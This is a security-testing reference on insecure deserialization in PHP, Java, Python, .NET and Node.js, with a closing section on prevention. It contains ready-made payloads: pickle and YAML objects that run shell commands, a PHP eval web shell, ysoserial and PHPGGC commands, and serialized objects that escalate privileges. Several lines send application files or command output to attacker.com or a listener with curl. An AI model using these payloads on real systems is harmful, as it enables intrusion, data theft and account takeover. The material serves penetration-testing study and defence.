# 🧬 Insecure Deserialization

Insecure Deserialization occurs when an application **deserializes untrusted data** without proper validation, allowing an attacker to manipulate serialized objects to achieve **Remote Code Execution (RCE)**, **Denial of Service (DoS)**, **Authentication Bypass**, or **Privilege Escalation**.

Unlike Command Injection, the attack surface here is the **serialization format itself** (Java objects, PHP objects, Python Pickle, .NET BinaryFormatter, etc.), and exploitation usually relies on chaining existing classes already present on the server (**gadget chains**) rather than injecting raw commands.

## 🧠 1. What is Deserialization?

Serialization converts an in-memory object into a byte stream (for storage or transmission); deserialization reverses this process, reconstructing the object.

serialization - serialize:
Object convert to string(xml/json/...) for save (property to string)
```
O:4:"User":2:{s:2:"id";i:100;s:8:"username";s:3:"ali";}
```

Deserialization (deserialize / unserialize):
 Converting serialized data (e.g., string or bytes) back into an object in memory. 
 
 Insecure Deserialization: 
 Deserializing untrusted user input, allowing attackers to manipulate object properties and trigger magic methods (e.g., __wakeup, __destruct in PHP) or gadget chains for automatic execution.

Common serialization formats and their native functions:

- **Java:** `ObjectInputStream.readObject()`
- **PHP:** `unserialize()`
- **Python:** `pickle.loads()` / `yaml.load()` (unsafe loaders)
- **.NET:** `BinaryFormatter.Deserialize()`, `JavaScriptSerializer` with `TypeNameHandling`
- **Ruby:** `Marshal.load()`, `YAML.load()`
- **Node.js:** `node-serialize`, unsafe `JSON.parse` + `eval`-based reconstruction

If the byte stream fed into these functions comes from user input (cookies, hidden form fields, API parameters, cache entries) **without a signature or type check**, an attacker can craft a malicious object graph that triggers unintended code execution during the deserialization process itself — often before any application logic even runs.

### PHP Serialized Format — Reading the Syntax

PHP's native `serialize()` output has a simple, readable grammar — understanding it is what lets you hand-edit a captured payload instead of only generating it with a script:

```
O:4:"User":2:{s:2:"id";i:100;s:8:"username";s:3:"ali";}
│ │   │     │  │   │    │     │   │        │   │
│ │   │     │  │   │    │     │   │        │   └─ value: 3-char string "ali"
│ │   │     │  │   │    │     │   │        └───── string key, length 8
│ │   │     │  │   │    │     │   └────────────── value: integer 100
│ │   │     │  │   │    │     └────────────────── string key, length 2
│ │   │     │  │   │    └──────────────────────── property count: 2
│ │   │     │  │   └───────────────────────────── class name: "User"
│ │   │     │  └───────────────────────────────── class name length: 4
│ │   │     └──────────────────────────────────── object marker
└─┴───┴────────────────────────────────────────── O = Object
```

Key type prefixes: `O:` object, `a:` array, `s:` string (length-prefixed — **changing a string's content without updating its length breaks parsing**), `i:` integer, `b:` boolean, `N;` null.

### Magic Methods (Auto-Invoked During Deserialization)

An Insecure Deserialization vulnerability exists because the target class defines a **magic method** that the language's runtime calls **automatically** as a side effect of the deserialize call itself — the attacker never calls it directly, they just need an instance of the class to exist.

|Language|Magic Method(s)|When It Fires|
|---|---|---|
|**PHP**|`__wakeup()`, `__unserialize()`|Immediately after `unserialize()` reconstructs the object|
|**PHP**|`__destruct()`|When the object is garbage-collected (often at end of script — reliable trigger)|
|**PHP**|`__toString()`|If the object is later used in a string context (chained gadget)|
|**Java**|`readObject()`|During `ObjectInputStream.readObject()`, per class in the chain|
|**Java**|`finalize()` / `hashCode()` / `equals()`|Called by gadget classes (e.g. `HashMap`) while rebuilding the object graph|
|**Python**|`__reduce__()`, `__setstate__()`|During `pickle.loads()` reconstruction|
|**Ruby**|`init_with()`, `marshal_load()`|During `YAML.load()` / `Marshal.load()`|

This is why source review matters as much as public gadget chains: **any class in the codebase with one of these methods that touches a dangerous sink (`eval`, `system`, file write, SQL) is a potential gadget**, even without a known public exploit.

## 📥 2. Vulnerable Code Example & Mechanics

### Java Example

```java
// Unsanitized deserialization of a user-controlled cookie
ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
Object obj = ois.readObject(); // Triggers readObject() of ANY class on the classpath
```

If an attacker crafts a serialized object referencing a "gadget" class (e.g. from Commons-Collections, Spring, or Groovy) whose `readObject()`/`finalize()`/`hashCode()` chain eventually calls `Runtime.exec()`, code execution occurs **during deserialization**, before any business logic runs.

### PHP Example

```php
// Unsanitized unserialize() of user input
$data = unserialize($_COOKIE['user_data']);
```

If a class with a `__wakeup()`, `__destruct()`, or `__toString()` magic method exists in the codebase, an attacker-crafted serialized string can trigger it (**PHP Object Injection**).

### Python Example

```python
import pickle
# Unsanitized pickle load of user-controlled data
data = pickle.loads(base64.b64decode(request.cookies['session']))
```

Pickle allows arbitrary code execution via the `__reduce__` method:

```python
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
```

### Custom "White-Box" Gadget Example (no public gadget chain needed)

Not every exploitable class comes from a well-known library — a lab/CTF or in-house app often ships its **own** vulnerable class, discoverable only via source review (white-box) or by guessing property names from error messages (black-box):

```php
class CodeRunner {
    public $inject;
    function __destruct() { eval($this->inject); }
}
```

Here the attacker doesn't need PHPGGC or a published chain at all — they simply craft the object by hand:

```
O:10:"CodeRunner":1:{s:6:"inject";s:10:"phpinfo();";}
O:10:"CodeRunner":1:{s:6:"inject";s:23:"print system($_GET[c]);";}
```

The second payload drops a one-liner web shell: once deserialized and the object is destroyed, `eval()` runs `print system($_GET[c]);`, so any later request with `?c=id` executes that command.

### Node.js Example (`node-serialize`)

`node-serialize` supports serializing **functions**, marked with a `_$$ND_FUNC$$_` prefix. When deserialized, the library `eval()`s that marked string back into a live function — if the attacker controls the serialized blob, they control the function body:

```javascript
var y = {
    'userName': function(){
        require('child_process').exec('curl http://attacker.com/?a=node', function(error, stdout, stderr){});
    },
}
var serialize = require('node-serialize');
console.log(serialize.serialize(y));
```

In practice the payload is crafted directly as a string (no need to run the serializer yourself if the function signature is known), then Base64-encoded for transport:

```javascript
const f = `{"userName":"_$$ND_FUNC$$_function(){require('child_process').exec('cat app.js|curl http://attacker.com/ -d @-', function(error,stdout,stderr){});}()"}`;
console.log(Buffer.from(f).toString('base64'));
```

Any endpoint that calls `serialize.unserialize()` on this value immediately executes the embedded shell command.

## 📍 3. Attack Surface & Discovery

### Common Locations

- **Session / Cookie Data:** Especially frameworks that serialize session state client-side (Java `JSESSIONID`-style tokens, PHP `PHPSESSID`, ASP.NET `ViewState`).
- **Hidden Form Fields:** `__VIEWSTATE`, `__EVENTVALIDATION` in ASP.NET WebForms.
- **API / RPC Parameters:** Java RMI, custom binary protocols, caching layers (Redis, Memcached objects passed through app logic).
- **Message Queues:** Serialized job/task objects in queues (Celery with pickle, Java JMS messages).
- **File Uploads:** Config files, `.ser` files, saved "session" or "state" exports that get re-imported.
- **Third-Party Integrations:** Webhooks or SSO tokens carrying serialized payloads instead of plain JSON/JWT.

### Fingerprinting Signatures (how to recognize the format)

|Format|Signature / Pattern|
|---|---|
|**Java**|Starts with `rO0` (Base64) or raw bytes `AC ED 00 05`|
|**PHP**|Pattern like `O:8:"ClassName":N:{...}` or `a:N:{...}`|
|**Python Pickle**|Often Base64; raw bytes start with `\x80\x04` (protocol 4) etc.|
|**.NET**|Base64 blobs in ViewState, or JSON with `"$type"` field when `TypeNameHandling` is enabled (Json.NET)|
|**Ruby**|YAML blocks with `!ruby/object:` tags|

### Discovery Techniques

- **Parameter / Cookie Inspection:** Look for Base64 blobs that decode to the signatures above.
- **Error Analysis:** Stack traces mentioning `ObjectInputStream`, `unserialize()`, `ClassNotFoundException`, or `InvalidClassException` strongly confirm native deserialization is in use.
- **Dependency Analysis:** Check `pom.xml` / `requirements.txt` / `composer.json` for known-vulnerable gadget libraries (Commons-Collections, Jackson-databind, Fastjson, Spring, Groovy, Hibernate).
- **Burp Suite Extensions:** `Java Deserialization Scanner`, `Freddy` (for JSON/XML based deserialization frameworks like Jackson, XStream, Fastjson).

## 🧪 4. Testing Methodologies

### 4.1 Passive / Baseline

Always capture a baseline request first. Replace the suspected serialized blob with a single corrupted byte and observe the error:

```
# Flip one byte / truncate the Base64 string
AAABBBccc... → AAABBBcc
```

- A generic `500` with a stack trace naming `ObjectInputStream`, `readObject`, or `unserialize` confirms native deserialization is happening server-side.

### 4.2 Active — Gadget Chain Generation (Java)

Use **ysoserial** to generate payloads for known gadget chains and test each against the endpoint:

```bash
java -jar ysoserial.jar CommonsCollections6 'id' > payload.bin
java -jar ysoserial.jar CommonsCollections6 'id' | base64 -w0

# Send as the cookie/parameter value, observe response/time/OOB
curl -s "$TARGET" -H "Cookie: session=$(java -jar ysoserial.jar CommonsCollections5 'sleep 10' | base64 -w0)"
```

Common chains to try: `CommonsCollections1-7`, `Spring1/2`, `Groovy1`, `Jdk7u21`, `URLDNS` (for pure OOB confirmation with no RCE needed).

### 4.3 Active — Blind Time-Based Detection

If output is not reflected, use a chain that triggers a time delay:

```bash
java -jar ysoserial.jar CommonsCollections6 'sleep 10' | base64 -w0
# Send → measure response time vs baseline
```

### 4.4 Active — Out-of-Band (OOB) Confirmation

The safest first test — confirms the class is instantiated without needing full RCE gadget chains:

```bash
# URLDNS payload just needs ANY class with hashCode() triggering a URL connection
java -jar ysoserial.jar URLDNS "http://<id>.oast.live/" | base64 -w0
```

Monitor the listener (`interactsh`, `Burp Collaborator`, `webhook.site`) for an inbound DNS/HTTP hit — this proves the payload was deserialized even with no visible error.

### 4.5 PHP Object Injection — Manual Crafting

```php
// If a vulnerable class is known from source review:
class Vulnerable {
    public $cmd = "id";
    function __destruct() { system($this->cmd); }
}
echo serialize(new Vulnerable());
// O:9:"Vulnerable":1:{s:3:"cmd";s:2:"id";}
```

Use **PHPGGC** (PHP Generic Gadget Chains) when the vulnerable class is from a known framework rather than custom code:

```bash
phpggc Laravel/RCE1 system id -b
```

### 4.6 Python Pickle — Manual Crafting

```python
import pickle, os, base64

class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))

payload = base64.b64encode(pickle.dumps(Exploit()))
print(payload)
```

For blind cases with no reflected output, chain `os.system` straight to an OOB exfiltration one-liner instead of a plain command — this confirms execution **and** exfiltrates data in one shot via your listener:

```python
import pickle, os
from base64 import b64encode

class Test(object):
    def __reduce__(self):
        return (os.system, ('curl http://<listener>:9191 -d "$(ls -la)"',))

evil_token = b64encode(pickle.dumps(Test()))
print(evil_token)
```

### 4.7 YAML Deserialization (PyYAML `yaml.load`)

`yaml.load()` with the default/unsafe `Loader` (or `yaml.unsafe_load()`) can instantiate arbitrary Python objects tagged with `!!python/object:` — the same `__reduce__` trick used for Pickle applies, just serialized as YAML instead of binary:

```python
import yaml, os
from base64 import b64encode

class Payload(object):
    def __reduce__(self):
        return (os.system, ('curl http://<listener>:9191 -d "$(ls -la)"',))

deserialized_data = yaml.dump(Payload())
print(b64encode(deserialized_data.encode()))
```

> Note the function used is `yaml.dump()`, not `yaml.load()` — you are _crafting the attacker's payload_ the same way the attacker would (by exploiting the fact that `dump`/`load` round-trip Python objects), then sending the resulting YAML/Base64 string to the target endpoint that calls the **unsafe** `yaml.load()` on it. `yaml.safe_load()` is not vulnerable to this — check which loader the target actually uses before assuming exploitability.

### 4.8 .NET ViewState / JSON.NET

```bash
# ysoserial.net for ViewState / BinaryFormatter / Json.NET gadgets
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "id" \
  --validationalg="HMACSHA256" --validationkey="<leaked_key>"
```

For Json.NET with `TypeNameHandling.All`, test by injecting a `"$type"` field pointing to a known gadget type (e.g. `System.Windows.Data.ObjectDataProvider`) in place of a normal JSON value.

## 🎭 5. Property Injection — Business Logic Manipulation (not just RCE)

A huge share of real-world Insecure Deserialization impact has **nothing to do with RCE** — the attacker simply edits a property on a serialized object the client controls, re-serializes it, and the server trusts it blindly. Always test this path even when no gadget chain / magic-method RCE is available.

### 5.1 Basic Field Tampering

Capture a legitimate serialized/URL-encoded object, decode it, and modify a field directly:

```
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjQ6InRlc3QiO3M6ODoicGFzc3dvcmQiO3M6NDoidGVzdCI7fQ%3D%3D
↓ URL-decode → Base64-decode
O:4:"User":2:{s:8:"username";s:4:"test";s:8:"password";s:4:"test";}
```

Swap the `username` value to impersonate another account — **the string-length prefix (`s:N:`) must match the new value's byte length or the parser rejects the object**:

```
O:4:"User":1:{s:8:"username";s:9:"meisamrce";}
O:4:"User":1:{s:8:"username";s:5:"admin";}
```

### 5.2 Privilege Flag Injection (adding properties the client isn't supposed to set)

If the application only validates `username`/`password` but blindly trusts _every_ property on the deserialized object, inject fields the legitimate login flow never sends — like an `isAdmin` flag the server-side code happens to check later:

```
O:4:"User":2:{s:8:"username";s:32:"200ceb26807d6bf99fd6f4f0d1ca54d4";s:7:"isAdmin";i:1;}
```

### 5.3 Nested Object Injection

If a property's value is itself expected to be an object (e.g. a `permissions` field), you can inject an **entirely different class instance** in its place as long as the application doesn't strictly type-check it — potentially escalating privileges or triggering a different gadget downstream:

```
O:4:"User":3:{s:8:"username";s:9:"meisamrce";s:7:"isAdmin";i:1;s:11:"permissions";O:10:"Permission":3:{s:9:"canDelete";i:1;s:9:"canUpdate";i:1;s:6:"canAdd";i:1;}}
```

### 5.4 Hash-Aware Field Tampering

When `username`/`password` fields are stored as hashes (commonly MD5 in legacy apps), you don't need to crack anything if you can find a **known plaintext → hash** pair for an existing or default account, or if the app lets you set a hash directly without re-hashing:

```
test          → 098f6bcd4621d373cade4e832627b4f6
admin         → 21232f297a57a5a743894a0e4a801fc3
administrator → 200ceb26807d6bf99fd6f4f0d1ca54d4
```

```
O:4:"User":3:{s:8:"username";s:32:"098f6bcd4621d373cade4e832627b4f6";s:8:"password";s:32:"098f6bcd4621d373cade4e832627b4f6";s:7:"isAdmin";i:0;}
O:4:"User":2:{s:8:"username";s:32:"200ceb26807d6bf99fd6f4f0d1ca54d4";s:7:"isAdmin";i:1;}
```

This confirms whether the server treats the field as an opaque pre-computed hash (vulnerable) vs. always re-hashing fresh input (not vulnerable to this specific trick).

> 🧠 Always test property injection **before** assuming you need a magic-method/RCE gadget — it's far more common in real apps and requires no payload generator at all, just understanding the object's expected shape.

## 🔗 6. Second-Order Injection — POP Chain Feeding Another Vulnerability

Sometimes the deserialized object's properties aren't used for logic directly — they flow into **another sink** later in the code (a classic **Property-Oriented Programming / POP chain**), turning Insecure Deserialization into a delivery mechanism for a second vulnerability class, e.g. Command Injection.

Example: the application deserializes a `User` object and later rebuilds a shell command from its properties, e.g. to generate a report file:

```php
system("php " . $this->fileName . " " . $this->username);
```

If `username`, `fileName`, and `fileExtension` are all attacker-controlled properties on the deserialized object, you can inject shell metacharacters into `username` to chain an additional OS command — combining Insecure Deserialization with classic Command Injection (see the Command Injection note for the full operator reference: `;`, `&&`, `||`, backticks, `$()`):

```
O:4:"User":6:{s:8:"username";s:12:"admin;ls -la";s:8:"password";N;s:16:"generatedStrings";a:2:{i:0;s:4:"test";i:1;s:13:"test284906319";}s:7:"command";s:6:"system";s:8:"fileName";s:19:"randomGenerator.php";s:13:"fileExtension";s:3:"php";}
```

Which results in the server executing:

```
system("php randomGenerator.php admin;ls -la");
```

**Takeaway:** don't stop analysis once you've confirmed the object deserializes safely with "normal" string values — trace where each individual property is _used_ afterward. A field that looks like harmless metadata (a filename, a generated string, a username passed to a report generator) may reach `system()`, `eval()`, a file path (`..` traversal), or a SQL query, each reachable only by first getting past the deserialization step.

## ✅ 7. Confirmation & Classification Matrix 

|Result Type|Description|Verification Criterion|
|---|---|---|
|**Direct (Non-blind) RCE**|Command output or error reflects execution|Reflected output, or stack trace naming a gadget class|
|**Indirect (Blind)**|Boolean state changes or time delays|Response status change or strict execution delay (+10s) vs baseline|
|**Out-of-Band (OOB)**|Interaction logged on external listener|DNS/HTTP hit on listener from a payload with no visible effect (e.g. `URLDNS`)|
|**DoS-only**|Crash or resource exhaustion, no code execution|App crash / memory spike with payloads like `CommonsCollections` billion-laughs-style chains or deeply nested objects|

_Note: Not all deserialization bugs give RCE — some only crash the process (DoS) or allow data tampering (e.g. unsigned ViewState / price tampering in a serialized cart object). Classify by actual impact observed, not by assumption._

## ⚒️ 8. Analysis Tools & Payload Repositories

- **ysoserial:** Java gadget chain payload generator (RCE / OOB).
- **ysoserial.net:** .NET equivalent for ViewState, BinaryFormatter, Json.NET, LosFormatter.
- **PHPGGC:** PHP Generic Gadget Chains for known frameworks (Laravel, Symfony, Drupal, WordPress, Monolog, etc.).
- **Burp Suite Extensions:** `Java Deserialization Scanner`, `Freddy` (JSON/XML deserialization fuzzer for Jackson, Fastjson, XStream, .NET).
- **OOB Listeners:** `interactsh`, `Burp Collaborator`, `webhook.site`.
- **Payload Resources:** [PayloadsAllTheThings - Insecure Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)

## 🛡️ 9. Prevention & Remediation

- ❌ **Avoid Native Deserialization of Untrusted Data:** Never call `readObject()`, `unserialize()`, `pickle.loads()`, or `BinaryFormatter.Deserialize()` on data that crosses a trust boundary.
- ✅ **Use Data-Only Formats:** Prefer JSON/XML with strict schemas over language-native object serialization when the data comes from the client.
- ✅ **Integrity Checks:** Sign serialized blobs (HMAC) and verify the signature **before** deserializing, with a constant-time comparison and a secret that is never exposed (e.g. ASP.NET ViewState MAC, Django's `signing` module).
- ✅ **Type Allowlisting:** If native deserialization is unavoidable, restrict it to an explicit allowlist of expected classes (Java `ObjectInputFilter`, PHP `unserialize($data, ['allowed_classes' => [...]])`, `TypeNameHandling.None` in Json.NET).
- ✅ **Dependency Hygiene:** Remove or patch known gadget-chain libraries (old Commons-Collections, Fastjson, XStream) that aren't actually needed at runtime.
- ✅ **Least Privilege & Sandboxing:** Run deserialization logic in a low-privileged, network-isolated process so a successful gadget chain has minimal blast radius.
- ✅ **Monitoring:** Alert on `ObjectInputStream`/`unserialize`-related exceptions, which are rare in normal operation and a strong indicator of probing.
- ✅ **Strict Schema / Reject Unknown Properties:** Never trust extra or unexpected fields on a deserialized object (`isAdmin`, nested sub-objects, etc.) — explicitly whitelist expected properties and re-validate business-critical flags (roles, permissions) server-side from the database, not from client-supplied object state.
- ✅ **Treat Every Deserialized Field as Untrusted Input Downstream:** Even after safe deserialization, any property later passed into `system()`, `eval()`, a file path, or a SQL query must go through the same sanitization/allowlisting as normal user input (prevents the POP-chain-to-command-injection pattern).

